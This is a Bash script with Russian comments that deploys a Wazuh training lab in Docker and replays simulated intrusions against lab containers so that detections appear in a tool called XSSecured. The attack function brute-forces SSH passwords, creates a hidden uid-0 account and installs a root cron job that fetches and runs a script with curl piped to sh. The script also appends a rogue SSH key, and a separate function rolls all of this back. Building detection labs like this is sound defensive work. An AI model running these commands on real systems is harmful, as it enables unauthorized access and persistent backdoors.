#!/bin/bash
# Учебный стенд Wazuh для XSSecured.
#   ./lab/lab.sh up                 поднять Wazuh и стенд (первый раз — сборка, несколько минут)
#   ./lab/lab.sh attack <сценарий>  bruteforce | admin | all | clean
#   ./lab/lab.sh status             что запущено, подключён ли агент
#   ./lab/lab.sh stop               остановить всё, данные сохраняются
# Все атаки идут только по контейнерам стенда в локальной сети Docker 172.30.66.0/24.
set -euo pipefail
LAB="$(cd "$(dirname "$0")" && pwd)"
WAZUH="${WAZUH_HOME:-$HOME/wazuh-runtime/single-node}"
MANAGER=single-node-wazuh.manager-1
NODES="lab-web-01 lab-db-01 lab-ws-01"   # машины под наблюдением Wazuh
VICTIM_IP=172.30.66.10
SSH_OPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ConnectTimeout=5 -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1"

say() { printf '\033[1m%s\033[0m\n' "$*"; }

ensure_env() {
  if [ -f "$LAB/.env" ]; then ensure_db_password; return; fi
  # webadmin — нормальный длинный пароль; у backup слабый пароль специально: его и подберёт атакующий
  local weak=(backup123 Backup2024 backup2025 qwerty123 Passw0rd)
  umask 077
  printf 'WEBADMIN_PASSWORD=%s\nBACKUP_PASSWORD=%s\n' "$(head -c 18 /dev/urandom | base64 | tr -d '/+=')" "${weak[RANDOM % ${#weak[@]}]}" > "$LAB/.env"
  ensure_db_password
}
ensure_db_password() {
  grep -q '^DB_PASSWORD=' "$LAB/.env" || printf 'DB_PASSWORD=%s\n' "$(head -c 18 /dev/urandom | base64 | tr -d '/+=')" >> "$LAB/.env"
}
envval() { grep "^$1=" "$LAB/.env" | cut -d= -f2-; }

wait_for() {  # wait_for <секунд> <описание> <команда…>
  local t=$1 what=$2; shift 2
  for ((i = 0; i < t; i += 5)); do "$@" >/dev/null 2>&1 && return 0; sleep 5; done
  echo "не дождался: $what" >&2; return 1
}

# После первого подключения менеджер присылает общие настройки, и агент перезагружается: правки файлов в этот момент
# Wazuh не увидит. Поэтому ждём, пока слежение проработает 40 секунд подряд без перезагрузки.
fim_ready() {
  docker exec "$1" bash -c '
    l=$(grep -E "Real-time file integrity monitoring started|Agent is reloading" /var/ossec/logs/ossec.log | tail -1)
    [[ $l == *"monitoring started"* ]] && (( $(date +%s) - $(date -d "${l:0:19}" +%s) >= 40 ))'
}

up() {
  ensure_env
  cd "$WAZUH"
  # каталог сертификатов создаёт root, обычному пользователю он не виден — проверяем изнутри контейнера
  if ! docker run --rm -v "$PWD/config/wazuh_indexer_ssl_certs:/c:ro" ubuntu:24.04 test -f /c/root-ca.pem; then
    say "Wazuh: выпускаю сертификаты"
    docker compose -f generate-indexer-certs.yml run --rm generator >/dev/null
  fi
  say "Wazuh: запускаю менеджер, индексатор и дашборд"
  docker compose up -d
  wait_for 300 "индексатор Wazuh" curl -skf -u admin:SecretPassword https://127.0.0.1:9200/_cluster/health
  # публичный корневой сертификат — XSSecured проверяет по нему индексатор
  docker exec single-node-wazuh.indexer-1 cat /usr/share/wazuh-indexer/config/certs/root-ca.pem > "$(dirname "$WAZUH")/root-ca.pem"
  say "Стенд: собираю и запускаю жертву, рабочую станцию админа и атакующего"
  cd "$LAB"
  # жертву создают заново — старую запись агента в менеджере убираем, иначе новый агент с тем же именем не подключится
  for n in $NODES; do
    docker inspect "$n" >/dev/null 2>&1 && continue
    old=$(docker exec $MANAGER /var/ossec/bin/agent_control -l | sed -nE "s/.*ID: ([0-9]+), Name: $n,.*/\1/p")
    if [ -n "$old" ]; then docker exec $MANAGER /var/ossec/bin/manage_agents -r "$old" >/dev/null; fi
  done
  docker compose --env-file .env up -d --build
  # Docker пересоздаёт контейнер и при изменении настроек: новая машина приходит без ключа, а менеджер помнит
  # старую запись с тем же именем и отказывает («Duplicate agent name»). Такую запись убираем — агент сам
  # повторит регистрацию.
  sleep 10
  for n in $NODES; do
    docker exec "$n" grep -q . /var/ossec/etc/client.keys 2>/dev/null && continue
    old=$(docker exec $MANAGER /var/ossec/bin/agent_control -l | sed -nE "s/.*ID: ([0-9]+), Name: $n,.*/\1/p")
    if [ -n "$old" ]; then docker exec $MANAGER /var/ossec/bin/manage_agents -r "$old" >/dev/null; fi
  done
  for n in $NODES; do
    wait_for 180 "подключение агента $n" sh -c "docker exec $MANAGER /var/ossec/bin/agent_control -l | grep -q '$n.*Active'"
    wait_for 300 "слежение за файлами на $n" fim_ready "$n"
  done
  say "Готово. Дашборд Wazuh: https://localhost:8443 (учётка по умолчанию из wazuh-docker, только localhost)"
}

ssh_as() {  # ssh_as <контейнер> <пользователь> <пароль> <команда>
  docker exec -e SSHPASS="$3" "$1" sshpass -e ssh $SSH_OPTS "$2@$VICTIM_IP" "$4"
}

bruteforce() {
  local pass; pass=$(envval BACKUP_PASSWORD)
  say "Атака 1/4: перебор паролей по SSH с 172.30.66.47"
  for u in admin ubuntu test oracle postgres backup; do
    for p in 123456 password admin 12345678 qwerty letmein; do
      docker exec -e SSHPASS="$p" lab-attacker sshpass -e ssh $SSH_OPTS "$u@$VICTIM_IP" true 2>/dev/null || true
    done
  done
  say "Атака 2/4: пароль backup подобран, вход"
  ssh_as lab-attacker backup "$pass" 'id; uname -a; sudo -n -l | tail -2'
  say "Атака 3/4: повышение прав и скрытая учётка с uid 0"
  ssh_as lab-attacker backup "$pass" 'sudo -n useradd -o -u 0 -g 0 -M -s /bin/bash sysupd && echo "sysupd:$(head -c 12 /dev/urandom | base64)" | sudo -n chpasswd'
  say "Атака 4/4: закрепление — задание cron и свой SSH-ключ"
  # задание cron обращается к адресу атакующего, где ничего не слушает: на стенде оно безвредно
  ssh_as lab-attacker backup "$pass" "sudo -n sh -c 'echo \"*/30 * * * * root curl -s http://172.30.66.47:8000/u.sh | sh\" > /etc/cron.d/sysupd' && mkdir -p ~/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK9lab0nly0key0for0xssecured0demo0000000000 op@unknown-host' >> ~/.ssh/authorized_keys"
}

admin() {
  local pass; pass=$(envval WEBADMIN_PASSWORD)
  say "Работа админа: webadmin с рабочей станции 172.30.66.20 включает тайм-аут простоя в настройках SSH"
  # /etc/hosts в контейнере подменяет Docker, поэтому правим настоящий файл конфигурации
  ssh_as lab-admin-ws webadmin "$pass" "echo '$pass' | sudo -S -p '' sh -c 'echo \"ClientAliveInterval 300  # webadmin: разрыв простаивающих сессий\" >> /etc/ssh/sshd_config' && tail -1 /etc/ssh/sshd_config"
}

clean() {
  say "Откат стенда: убираю следы атаки и запись админа"
  docker exec lab-web-01 sh -c 'userdel sysupd 2>/dev/null; rm -f /etc/cron.d/sysupd; sed -i "/op@unknown-host/d" /home/backup/.ssh/authorized_keys 2>/dev/null; sed -i "/^ClientAliveInterval 300/d" /etc/ssh/sshd_config; true'
}

case "${1:-}" in
  up) up ;;
  attack)
    case "${2:-}" in
      bruteforce) bruteforce ;;
      admin) admin ;;
      all) admin; sleep 20; bruteforce ;;
      clean) clean ;;
      *) echo "сценарии: bruteforce | admin | all | clean" >&2; exit 2 ;;
    esac
    say "Срабатывания появятся в Wazuh и в XSSecured в течение минуты" ;;
  status)
    (cd "$WAZUH" && docker compose ps --format '{{.Name}}\t{{.Status}}')
    (cd "$LAB" && docker compose ps --format '{{.Name}}\t{{.Status}}')
    for n in $NODES; do docker exec $MANAGER /var/ossec/bin/agent_control -l 2>/dev/null | grep "$n" || echo "агент $n не подключён"; done ;;
  stop)
    (cd "$LAB" && docker compose stop)
    (cd "$WAZUH" && docker compose stop) ;;
  *) sed -n '2,8p' "$0" | sed 's/^# \{0,1\}//'; exit 2 ;;
esac
